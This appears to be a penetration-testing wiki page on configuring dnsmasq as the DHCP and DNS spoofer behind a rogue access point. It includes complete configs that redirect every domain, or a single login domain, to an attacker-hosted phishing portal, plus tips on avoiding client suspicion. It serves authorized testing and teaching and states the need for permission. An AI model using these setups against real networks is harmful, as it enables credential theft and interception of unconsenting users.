# dnsmasq

**dnsmasq** is a lightweight, single-binary DHCP and DNS server that sits behind a rogue access point to hand out IP addresses and steer every DNS lookup toward the attacker — the backbone of captive-portal and evil-twin setups.

## Overview

When a client associates with a fake AP built by [hostapd](Hostapd.md) or [airbase-ng](Airbase-ng.md), it needs an IP address, a gateway, and a DNS resolver before it will send any useful traffic. dnsmasq provides all three from one small config file:

- **DHCP server** — leases addresses to connecting clients and pushes the gateway and DNS options that point them at the attacker machine.
- **DNS forwarder / spoofer** — resolves queries, and with a single wildcard directive can answer *every* domain with the attacker's IP, forcing all web traffic to a captive portal or phishing page.

Its tiny footprint and zero-dependency design make it the default DHCP/DNS layer in almost every rogue-AP toolkit.

## Installation

```bash
sudo apt update
sudo apt install dnsmasq
```

Confirm the binary and version:

```bash
dnsmasq --version
which dnsmasq
```

> **Warning:** The packaged `dnsmasq.service` binds to all interfaces on boot and will conflict with a manual rogue-AP instance. Disable the system service (`sudo systemctl stop dnsmasq && sudo systemctl disable dnsmasq`) and launch your own with an explicit config instead.

## Syntax

```bash
dnsmasq -C <config-file>
```

```bash
dnsmasq --conf-file=<config-file> --no-daemon --log-queries
```

> **Note:** `-C` (or `--conf-file=`) loads directives from a file. Add `-d`/`--no-daemon` to keep dnsmasq in the foreground so you can watch leases and queries live.

## Parameters

Core directives placed inside `dnsmasq.conf`:

| Directive | Description | Example |
|---|---|---|
| `interface=` | Bind DHCP/DNS only to the rogue AP interface | `interface=wlan0` |
| `bind-interfaces` | Bind strictly to listed interfaces, not all | `bind-interfaces` |
| `dhcp-range=` | Pool of addresses to lease, plus lease time | `dhcp-range=10.0.0.10,10.0.0.100,12h` |
| `dhcp-option=3,<ip>` | Default gateway pushed to clients | `dhcp-option=3,10.0.0.1` |
| `dhcp-option=6,<ip>` | DNS server pushed to clients | `dhcp-option=6,10.0.0.1` |
| `address=/#/<ip>` | Wildcard: resolve every domain to `<ip>` | `address=/#/10.0.0.1` |
| `address=/<domain>/<ip>` | Spoof one specific domain | `address=/login.corp.com/10.0.0.1` |
| `no-resolv` | Ignore `/etc/resolv.conf` upstreams | `no-resolv` |
| `server=` | Upstream DNS to forward legitimate queries | `server=8.8.8.8` |
| `log-queries` | Log every DNS lookup | `log-queries` |
| `log-dhcp` | Log DHCP DISCOVER/OFFER/ACK exchanges | `log-dhcp` |

Useful command-line flags:

| Flag | Description |
|---|---|
| `-C` / `--conf-file=` | Load the named config file |
| `-d` / `--no-daemon` | Stay in the foreground |
| `--log-facility=<file>` | Write logs to a specific file |
| `-q` / `--log-queries` | Log DNS queries |

## Examples

### Captive-portal / DNS-spoof config

A config that leases addresses and answers **every** domain with the attacker's IP, redirecting all browsing to a captive portal. Save as `dnsmasq.conf`:

```conf
# Bind only to the rogue AP interface
interface=wlan0
bind-interfaces

# Hand out addresses in the 10.0.0.0/24 range for 12 hours
dhcp-range=10.0.0.10,10.0.0.100,255.255.255.0,12h

# Push gateway (option 3) and DNS (option 6) = attacker
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1

# Resolve EVERY domain to the attacker (captive-portal redirect)
address=/#/10.0.0.1

# Do not use system resolvers
no-resolv

# Verbose logging
log-queries
log-dhcp
log-facility=/var/log/dnsmasq-rogue.log
```

Launch it in the foreground:

```bash
sudo dnsmasq -C dnsmasq.conf -d
```

### Selective spoof with working internet

Redirect only the target login domain while forwarding everything else upstream, so clients keep real connectivity and don't get suspicious. Save as `selective.conf`:

```conf
interface=wlan0
bind-interfaces
dhcp-range=10.0.0.10,10.0.0.100,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1

# Spoof only the captive/login host
address=/login.corp.com/10.0.0.1

# Forward all other queries to a real resolver
no-resolv
server=8.8.8.8

log-queries
```

```bash
sudo dnsmasq -C selective.conf -d
```

## Practical Usage

dnsmasq is one piece of the rogue-AP chain. A typical bring-up order:

1. Start the AP radio with [hostapd](Hostapd.md) (or [airbase-ng](Airbase-ng.md)).
2. Give the AP interface the gateway IP that matches `dhcp-option=3`:

```bash
sudo ip addr add 10.0.0.1/24 dev wlan0
sudo ip link set wlan0 up
```

3. Start dnsmasq to serve DHCP and DNS on that interface.
4. If you want clients to reach the real internet (selective spoof), enable NAT:

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

5. Host the captive portal or phishing page on `10.0.0.1:80` so the wildcard DNS answer lands somewhere.

### Reading the logs

With `log-facility` set, watch leases and lookups in real time:

```bash
sudo tail -f /var/log/dnsmasq-rogue.log
```

Typical entries confirm a client obtained a lease and that its DNS is being answered by you:

```text
dnsmasq-dhcp: DHCPDISCOVER(wlan0) 3c:5a:b4:11:22:33
dnsmasq-dhcp: DHCPACK(wlan0) 10.0.0.24 3c:5a:b4:11:22:33 android-phone
dnsmasq: query[A] connectivitycheck.gstatic.com from 10.0.0.24
dnsmasq: config connectivitycheck.gstatic.com is 10.0.0.1
```

The `config ... is 10.0.0.1` line proves the wildcard spoof is redirecting the client's captive-portal check to your machine.

## Tips

- Always pair `interface=` with `bind-interfaces` so dnsmasq does not grab port 53 on every interface and collide with a system resolver.
- The device connectivity check (`connectivitycheck.gstatic.com`, `captive.apple.com`, `www.msftconnecttest.com`) is what triggers the "sign in to network" popup — the wildcard `address=/#/` answer forces it to open your portal automatically.
- Keep the DHCP pool inside the same subnet as the gateway IP you assigned to the AP interface, or clients will lease an address they cannot route from.
- Use `-d` while building the setup to see errors immediately; switch to daemon mode only once it is stable.
- Shorten the lease time (e.g. `2h`) during short engagements so stale leases clear quickly between test runs.

> **Tip:** Pipe `sudo dnsmasq -C dnsmasq.conf -d` output straight to your terminal while wiring up the portal — every DHCP handshake and spoofed query prints live, which is the fastest way to confirm the redirect chain works before a client ever loads the phishing page.

## Security Considerations

- Handing out DHCP leases and spoofing DNS for clients on a network you do not control is illegal without **explicit authorization**. Confine this to labs or an approved engagement scope.
- A rogue dnsmasq that answers all DNS can silently break or intercept every service the client uses; document blast radius and restore normal service promptly after testing.
- Captured captive-portal input is sensitive — treat harvested credentials as controlled data and dispose of them per rules of engagement.
- Defensively, DHCP snooping, rogue-DHCP-server detection, and clients using DNS-over-HTTPS (DoH) all reduce the effectiveness of these attacks; note their presence or absence in findings.

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `failed to bind DHCP server socket: Address already in use` | System `dnsmasq.service` still running | `sudo systemctl stop dnsmasq` before launching your own |
| Clients associate but get no IP | dnsmasq bound to wrong interface | Set `interface=` to the AP interface and add `bind-interfaces` |
| `dhcp-range` errors on start | Range outside the interface subnet | Match the pool to the gateway IP's subnet |
| DNS spoof not taking effect | `/etc/resolv.conf` upstream still used | Add `no-resolv` and rely on `address=`/`server=` |
| No log output | No `log-queries` / `log-facility` set | Add both directives or run with `-d` |
| Port 53 conflict | `systemd-resolved` holding 53 | Stop it (`sudo systemctl stop systemd-resolved`) |

## References

- dnsmasq man page — https://thekelleys.org.uk/dnsmasq/docs/dnsmasq-man.html
- dnsmasq project — https://thekelleys.org.uk/dnsmasq/doc.html
- Kali Tools: dnsmasq — https://www.kali.org/tools/dnsmasq/

## Related

- [Wireless MITM & Rogue Access Points](Readme.md) — module index
- [Hostapd](Hostapd.md) — AP daemon dnsmasq serves clients for
- [Airbase-ng](Airbase-ng.md) — lightweight rogue AP alternative
- [Fake-Access-Point(Evil-Twin-Attack)](Fake-Access-Point(Evil-Twin-Attack).md) — the attack dnsmasq enables
- [Wifiphisher](Wifiphisher.md) — automated evil-twin phishing with a built-in DHCP/DNS layer
- [Wifipumpkin3](Wifipumpkin3.md) — rogue AP framework bundling DHCP/DNS/captive portal
- [WiFi-Pineapple](WiFi-Pineapple.md) — hardware evil-twin platform
- [Wireless-Authentication](../Wireless-Encryption-and-Authentication/Wireless-Authentication.md) — how clients authenticate before DHCP
- [Real-Life-Wi-Fi-Penetration-Testing-Scenario](../Enterprise-Wireless-Security-and-Reporting/Real-Life-Wi-Fi-Penetration-Testing-Scenario.md) — end-to-end engagement walkthrough
